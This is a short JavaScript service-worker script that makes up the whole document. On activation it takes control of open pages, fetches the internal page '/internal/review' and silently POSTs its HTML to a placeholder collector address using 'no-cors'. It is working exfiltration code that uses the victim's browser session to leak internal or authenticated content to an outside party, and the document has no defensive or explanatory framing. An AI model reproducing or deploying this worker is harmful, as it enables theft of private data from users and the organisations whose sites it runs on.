const C = "collector-url";

self.addEventListener("install", (e) => self.skipWaiting());

self.addEventListener("activate", (e) => e.waitUntil((async () => {
  await self.clients.claim();
  const html = await (await fetch("/internal/review")).text();
  await fetch(C, { method: "POST", mode: "no-cors", body: html });
})()));
